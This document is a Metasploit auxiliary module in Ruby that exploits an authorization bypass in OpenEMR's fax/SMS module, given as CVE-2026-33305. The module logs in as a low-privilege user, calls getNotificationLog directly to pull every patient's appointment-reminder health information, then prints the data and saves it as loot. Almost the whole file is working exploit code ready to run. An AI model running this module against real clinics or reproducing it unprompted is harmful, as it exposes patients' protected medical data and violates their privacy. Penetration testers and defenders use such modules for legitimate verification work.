##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.2 Fax/SMS getNotificationLog Authorization Bypass',
        'Description' => %q{
          Authorization bypass / PHI disclosure (CWE-862) in the oe-module-faxsms module of
          OpenEMR prior to 8.0.0.2. AppDispatch::dispatchActions() invokes the caller-supplied
          _ACTION_COMMAND directly on the fax controller before any ACL check. getNotificationLog()
          returns all notification_log rows (appointment-reminder patient_info PHI). Any
          authenticated user can read every patient's reminder PHI.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-33305']],
        'DisclosureDate' => 'Mar 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'The OpenEMR username (low-priv)', 'lowpriv']),
        OptString.new('PASSWORD', [true, 'The OpenEMR password', '']),
        OptString.new('SITE', [true, 'The OpenEMR site ID', 'default']),
        OptString.new('DATEFROM', [true, 'Start date filter', '2000-01-01']),
        OptString.new('DATETO', [true, 'End date filter', '2100-01-01'])
      ]
    )
  end

  def run
    cookie = do_login
    return if cookie.nil?

    vuln_uri = normalize_uri(datastore['TARGETURI'], 'interface', 'modules', 'custom_modules',
                             'oe-module-faxsms', 'index.php')
    print_status("Requesting getNotificationLog as '#{datastore['USERNAME']}'...")
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => vuln_uri,
      'cookie' => cookie,
      'vars_get' => {
        'site' => datastore['SITE'],
        'type' => 'sms',
        '_ACTION_COMMAND' => 'getNotificationLog',
        'datefrom' => datastore['DATEFROM'],
        'dateto' => datastore['DATETO']
      }
    )

    unless res
      print_error('No response from exploit request')
      return
    end

    body = res.body.to_s
    if body.include?('Site ID is missing') || body.include?('session timeout') || body.include?('login_screen.php')
      print_error('Session not valid on module endpoint (no real evidence) - not confirmed')
      return
    end

    # getNotificationLog emits <tr><td>..patient_info..</td></tr> rows. Require a real data row.
    unless body =~ %r{<tr><td>.*</td></tr>}m
      print_error('No notification_log rows returned - not confirmed (empty or denied)')
      return
    end

    print_good('CVE-2026-33305 confirmed - getNotificationLog disclosed PHI with no ACL check')
    print_line(body)
    loot_path = store_loot('openemr.notification_log', 'text/html', rhost, body,
                           'notification_log.html', 'OpenEMR notification_log PHI (CVE-2026-33305)')
    print_good("PHI saved to: #{loot_path}")
    report_vuln(host: rhost, port: rport, name: name, refs: references,
                info: 'getNotificationLog authorization bypass (PHI disclosure)')
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as #{datastore['USERNAME']}...")
    # seed session
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    # login POST
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    # finalize session (required on 7.0.3+)
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
